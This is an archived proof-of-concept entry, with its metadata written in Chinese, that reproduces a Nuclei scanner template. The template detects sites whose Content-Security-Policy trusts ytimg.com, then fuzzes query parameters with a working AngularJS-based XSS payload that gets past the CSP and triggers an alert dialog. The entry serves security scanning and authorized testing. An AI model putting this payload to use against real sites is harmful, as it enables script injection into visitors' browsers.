---
title: 'ytimg-s-csp-bypass: Content-Security-Policy Bypass - YTImg S'
cve: ''
severity: 中危
type: ''
vendor: ''
product: YTImg S
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ytimg-s-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/0Sj5Rz6lcm_bMolkJXJP4AnBD8FAnEyHbBTU6WdfcoH7MsTSs-_py1_yJv5MLtDNlwzCZ1I3E2eyl_pyCW94OZOHubZZWNOna4sEa-iCO8VB
references:
- https://s4e.io/tools/ytimg-s-content-security-policy-bypass-scanner
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://stackoverflow.com/questions/64808475/csp-for-embedding-youtube-video
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://jloh.co/posts/youtube-csp/
---

# ytimg-s-csp-bypass: Content-Security-Policy Bypass - YTImg S

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0Sj5Rz6lcm_bMolkJXJP4AnBD8FAnEyHbBTU6WdfcoH7MsTSs-_py1_yJv5MLtDNlwzCZ1I3E2eyl_pyCW94OZOHubZZWNOna4sEa-iCO8VB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：YTImg S
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ytimg-s-csp-bypass

info:
  name: Content-Security-Policy Bypass - YTImg S
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ytimg-s,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ytimg.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ytimg_s_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://s.ytimg.com/yts/jslib/angular.min-vfl8oYsy-.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ytimg_s_csp_xss == true"
# digest: 490a00463044022046e0e76b139d1eb9ba2df3042a4cc0d667285721bd490f191f479762e5f8da8f02204b28bd86068678e95c61ef30c92555bc86504d5ca8afb1cf121e6d2eccc94bf6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ytimg-s-csp-bypass-content-security-policy-bypass-ytimg-s.yaml`](../../pocs/2025/2025_ytimg-s-csp-bypass-content-security-policy-bypass-ytimg-s.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ytimg-s-csp-bypass.yaml
- https://s4e.io/tools/ytimg-s-content-security-policy-bypass-scanner
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://stackoverflow.com/questions/64808475/csp-for-embedding-youtube-video
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://jloh.co/posts/youtube-csp/
